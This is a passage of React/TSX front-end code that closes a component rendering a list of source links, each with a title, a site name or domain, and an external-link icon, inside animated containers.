                    title={src.snippet ? `${src.title}\n${src.snippet}` : src.title}
                    className="flex items-center gap-2 min-h-[38px] text-[13px] border-t hover:underline underline-offset-[3px]"
                    style={{ borderColor: 'var(--border-subtle)' }}
                  >
                    <span className="min-w-0 truncate">{src.title}</span>
                    <span className="ui-sub flex-1 min-w-[60px] truncate">
                      {src.siteName || extractDomain(safeUrl)}
                    </span>
                    <ExternalLink
                      strokeWidth={1.6}
                      className="w-3.5 h-3.5 shrink-0"
                      style={{ color: 'var(--text-muted)' }}
                    />
                  </a>
                );
              })}
            </div>
          </m.div>
        )}
      </AnimatePresence>
    </m.div>
  );
});
